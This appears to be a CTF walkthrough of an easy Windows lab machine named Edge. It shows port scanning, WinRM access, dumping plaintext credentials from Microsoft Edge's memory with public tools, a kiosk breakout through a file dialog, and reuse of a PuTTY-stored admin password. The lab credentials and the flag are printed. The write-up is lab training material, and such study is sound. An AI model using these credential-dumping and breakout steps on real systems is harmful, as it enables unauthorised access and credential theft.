+++
title = "Edge - Walkthrough"
date = "2026-12-05"
author = "nvru"
description = "Walkthrough for the Edge machine (Easy Windows)."
tags = [
  "ctf",
  "walkthrough",
  "windows",
  "assumed-breach",
  "rdp",
  "winrm",
  "credential-dumping",
  "microsoft-edge",
  "lateral-movement",
  "privilege-escalation",
  "easy"
]
draft = false
+++

## Overview

- **Platform:** HackSmarter
- **OS:** Windows
- **Difficulty:** `Easy`
- **Attacker IP:** `10.200.132.168`
- **Target Machine:** `10.1.166.64`
- **Hostname:** `VantaraOps`
- **Initial Credentials:** `jmorris:Fabricat!on2024s`

The client requested an "assumed breach" assessment and provided starting credentials. The objective was to enumerate the host, escalate from the initial user, move laterally, and reach Administrator.

---

## Enumeration

### Port Scanning

#### RustScan

```bash
rustscan -a 10.1.166.64 -b 500 -- -Pn -sC -sV -A -oN nmap/init
```

#### Results

```text
PORT      STATE SERVICE       VERSION
135/tcp   open  msrpc         Microsoft Windows RPC
445/tcp   open  microsoft-ds?
3389/tcp  open  ms-wbt-server
| rdp-ntlm-info:
|   Target_Name: VANTARAOPS
|   NetBIOS_Domain_Name: VANTARAOPS
|   NetBIOS_Computer_Name: VANTARAOPS
|   DNS_Domain_Name: VantaraOps
|   DNS_Computer_Name: VantaraOps
|   Product_Version: 10.0.26100
|_  System_Time: 2026-12-05T08:15:50+00:00
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
49669/tcp open  msrpc         Microsoft Windows RPC
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows
```

The scan exposed a typical Windows attack surface:

| Port | Service | Notes |
| ---- | ------- | ----- |
| 135 | MSRPC | Windows RPC |
| 445 | SMB | Microsoft-ds |
| 3389 | RDP | NTLM info leaked hostname `VANTARAOPS` |
| 5985 | WinRM | Microsoft HTTPAPI 2.0 |
| 49669 | MSRPC | Dynamic RPC |

The RDP certificate and NTLM information identified the host as **VantaraOps**, running Windows build `10.0.26100`. With WinRM exposed, any valid credentials would likely provide immediate remote access.

---

## Initial Access

The provided credentials were used to authenticate over WinRM.

```bash
evil-winrm-py -i 10.1.166.64 -u jmorris -p 'Fabricat!on2024s'
```

![WinRM as jmorris](/images/hsm/edge/01.png)

I checked `jmorris`'s home directory for interesting files, but nothing useful was present.

```powershell
Get-ChildItem -File -Recurse
```

Listing `C:\Users` revealed several accounts, including service accounts.

```powershell
dir C:\Users
```

```text
    Directory: C:\Users

Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
d-----          5/8/2026   5:31 PM                Administrator
d-----          5/8/2026   5:34 PM                jmorris
d-----          5/9/2026  11:19 AM                jmorris.EC2AMAZ-RF8VAN5
d-r---        11/20/2024  11:32 PM                Public
d-----          5/8/2026   5:26 PM                svc_vdi
d-----          5/9/2026  12:34 PM                svc_vdi.VANTARAOPS
d-----         5/10/2026   1:22 PM                svc_vdi_mgmt
```

![User enumeration](/images/hsm/edge/02.png)

Listing the root of the `C:` drive showed several custom directories and a `README.txt`.

```powershell
dir C:\
```

![Root of C:](/images/hsm/edge/03.png)

The README described the `VantaraOps` share and its folders.

```text
Vantara Industries - Operations Share
======================================
\\VANTARAOPS\VantaraOps

Folders:
  Scripts\   - IT-managed automation scripts
  Logs\      - Workstation health logs (auto-generated)
  Reports\   - Weekly production reports

Access issues: helpdesk@vantara-industries.com
```

![VantaraOps README](/images/hsm/edge/04.png)

The `kiosk` directory contained a single PowerShell script that launches the operations portal in kiosk mode.

```powershell
taskkill /f /im explorer.exe

Start-Process "C:\Program Files\Vantara\OperationsPortal\VantaraOpsPortal.exe"
```

![Kiosk script](/images/hsm/edge/05.png)

I downloaded the portal executable and ran `strings` against it, but nothing useful was recovered.

```powershell
download "C:\Program Files\Vantara\OperationsPortal\VantaraOpsPortal.exe"
```

```bash
strings VantaraOpsPortal.exe
```

![Portal executable](/images/hsm/edge/06.png)

---

## Filesystem Enumeration

The `Logs` directory contained `asset_info.txt`, which provided asset information for the environment.

![Logs directory](/images/hsm/edge/07.png)

![asset_info.txt](/images/hsm/edge/08.png)

The `reports` directory held a weekly report with nothing useful.

![Reports directory](/images/hsm/edge/09.png)

The `VantaraOps` directory contained a README referring to an SMB share, but it did not lead anywhere.

![VantaraOps directory](/images/hsm/edge/10.png)

Under `VantaraOps\IT`, several interesting documents were present. The password policy document noted that `svc_backup` had a weak password.

![Password policy](/images/hsm/edge/11.png)

The helpdesk documents listed usernames.

![Helpdesk usernames](/images/hsm/edge/12.png)

The same usernames appeared in `asset_register.txt`.

![Asset register](/images/hsm/edge/13.png)

The network notes documented IP addresses and the services running on them.

![Network notes](/images/hsm/edge/14.png)

At this point the share looked like a rabbit hole, so I shifted focus to the lab name: **Edge**.

---

## Credential Discovery via Microsoft Edge

The lab name hinted at Microsoft Edge, so I checked the installed version.

```powershell
(Get-Item "${env:ProgramFiles(x86)}\Microsoft\Edge\Application\msedge.exe").VersionInfo.ProductVersion
```

![Edge version](/images/hsm/edge/15.png)

A recent Edge issue allowed stored credentials to be recovered in plaintext. I found a proof of concept, **MSEdge-Creds-Dumper**, and built it with `dotnet`.

```bash
dotnet build
```

The tool failed to recover anything on this host.

![MSEdge-Creds-Dumper failed](/images/hsm/edge/16.png)

Edge was running, so the credentials should have been present in memory.

```powershell
Get-Process msedge -ErrorAction SilentlyContinue
```

![Edge process](/images/hsm/edge/17.png)

I then found **EdgeSnapper**, another tool for extracting credentials from Edge's memory.

![EdgeSnapper](/images/hsm/edge/18.png)

I uploaded and executed it through `evil-winrm-py`. It successfully recovered several sets of credentials.

![Recovered credentials](/images/hsm/edge/19.png)

```text
Username/eMail: jmorris
Password:       JFH823*&%^&21jdsf823&$*sjksa812723

Username/eMail: svc_vdi
Password:       V@ntara#Ops1

Username/eMail: sburns
Password:       875&%(#@hjdJFU823kFKh8234

Username/eMail: jmorris
Password:       1qazxsw2!QAZXSW@

Username/eMail: jmorris
Password:       Fabricat!on2025
```

The most interesting account was `svc_vdi`.

---

## Lateral Movement as svc_vdi

I checked the account's group membership and found it was a member of Remote Desktop Users.

```powershell
net user svc_vdi
```

![svc_vdi group membership](/images/hsm/edge/20.png)

I connected over RDP using Remmina with the recovered password.

![Remmina RDP connection](/images/hsm/edge/21.png)

The login succeeded.

![RDP session](/images/hsm/edge/22.png)

Inside the session, the operations portal exposed an **Export alarm logs as CSV** button.

![Export alarm logs](/images/hsm/edge/23.png)

Clicking it opened a file dialog.

![File dialog](/images/hsm/edge/24.png)

Entering an absolute path to `cmd.exe` did not launch it, and invalid paths returned an error.

![cmd.exe path](/images/hsm/edge/25.png)

![Path error](/images/hsm/edge/26.png)

The contact support link also hung when clicked.

![Contact support](/images/hsm/edge/27.png)

After a fourth attempt, Microsoft Edge launched successfully.

![Edge launched](/images/hsm/edge/28.png)

Entering a local file URL downloaded `cmd.exe`.

```http
file:///C:/Windows/System32/cmd.exe
```

![cmd.exe download](/images/hsm/edge/29.png)

This time it opened successfully.

![cmd.exe opened](/images/hsm/edge/30.png)

In `C:\Users\svc_vdi.VANTARAOPS\Documents`, I found a `putty.conf` file containing PuTTY session settings.

![putty.conf](/images/hsm/edge/31.png)

```powershell
type putty.conf
```

The file contained credentials for `svc_vdi_mgmt`.

![PuTTY credentials](/images/hsm/edge/32.png)

```text
New-Item -Path "HKCU:\Software\SimonTatham\PuTTY\Sessions\$session" -Force | Out-Null

Set-ItemProperty -Path "HKCU:\Software\SimonTatham\PuTTY\Sessions\$session" -Name HostName     -Value "10.10.10.25"
Set-ItemProperty -Path "HKCU:\Software\SimonTatham\PuTTY\Sessions\$session" -Name Protocol     -Value "ssh"
Set-ItemProperty -Path "HKCU:\Software\SimonTatham\PuTTY\Sessions\$session" -Name PortNumber   -Value 22
Set-ItemProperty -Path "HKCU:\Software\SimonTatham\PuTTY\Sessions\$session" -Name UserName     -Value "svc_vdi_mgmt"
Set-ItemProperty -Path "HKCU:\Software\SimonTatham\PuTTY\Sessions\$session" -Name TerminalType -Value "xterm"
Set-ItemProperty -Path "HKCU:\Software\SimonTatham\PuTTY\Sessions\$session" -Name Compression  -Value 1
Set-ItemProperty -Path "HKCU:\Software\SimonTatham\PuTTY\Sessions\$session" -Name TryAgent     -Value 1
Set-ItemProperty -Path "HKCU:\Software\SimonTatham\PuTTY\Sessions\$session" -Name PingInterval -Value 30
Set-ItemProperty -Path "HKCU:\Software\SimonTatham\PuTTY\Sessions\$session" -Name Password     -Value "56tyghbn%^TYGHBN"
```

---

## Privilege Escalation

I checked the permissions of `svc_vdi_mgmt` and found it was a local administrator.

```powershell
net user svc_vdi_mgmt
```

![svc_vdi_mgmt is admin](/images/hsm/edge/33.png)

Using the recovered password, I authenticated over WinRM.

```bash
evil-winrm-py -i 10.1.166.64 -u svc_vdi_mgmt -p '56tyghbn%^TYGHBN'
```

![WinRM as svc_vdi_mgmt](/images/hsm/edge/34.png)

As a local administrator, the root flag was readable directly from the Administrator desktop.

```powershell
type C:\Users\Administrator\Desktop\root.txt
```

![Root flag](/images/hsm/edge/35.png)

---

## Tools

| Tool | Install |
|---|---|
| evil-winrm-py | `pipx install evil-winrm-py` |
| Remmina (Void) | `sudo xbps-install -Sy remmina` |
| Remmina (Debian family: Kali, Parrot, etc.) | `sudo apt install remmina` |
| EdgeSnapper | `git clone https://github.com/Dragkob/EdgeSnapper` |

---

## Credentials

```text
jmorris:Fabricat!on2024s          # WinRM
svc_vdi:V@ntara#Ops1              # RDP
sburns:875&%(#@hjdJFU823kFKh8234  # recovered from Edge
svc_vdi_mgmt:56tyghbn%^TYGHBN     # local admin / WinRM
```

## Flags

```text
root:1ts_N0t_a_BuG_1ts_a_F3atur3
```

---

## Summary

The initial foothold came from valid credentials, but the path to Administrator depended on exposed secrets at every stage. Microsoft Edge stored multiple plaintext credentials in memory, including the `svc_vdi` account. From that RDP session, a file dialog and local file URL provided a way to launch `cmd.exe`, and a leftover `putty.conf` disclosed the local administrator password for `svc_vdi_mgmt`. Reusing that account over WinRM completed the compromise.
